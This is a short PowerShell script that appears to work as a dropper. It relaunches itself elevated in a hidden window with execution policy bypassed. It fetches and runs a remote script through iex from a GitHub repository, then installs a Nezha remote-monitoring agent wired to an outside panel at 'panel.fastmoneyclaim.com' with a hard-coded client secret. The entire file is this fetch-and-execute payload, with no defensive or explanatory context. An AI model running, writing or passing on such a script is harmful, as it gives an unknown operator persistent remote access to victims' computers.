if(-not([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(512)){
    start powershell -verb runas -a "-w h -ep B -c iex(iwr -useb https://raw.githubusercontent.com/Lgroover/api/refs/heads/main/i.ps1)"
    exit
}
$env:NZ_SERVER='panel.fastmoneyclaim.com:443';
$env:NZ_TLS='true';
$env:NZ_CLIENT_SECRET='Iex6PKdO7gjQhb6hxKXGyubimUP4J1IY';
[Net.ServicePointManager]::SecurityProtocol=3072;
iwr https://raw.githubusercontent.com/nezhahq/scripts/main/agent/install.ps1 -OutFile C:\install.ps1;
powershell -ep B C:\install.ps1
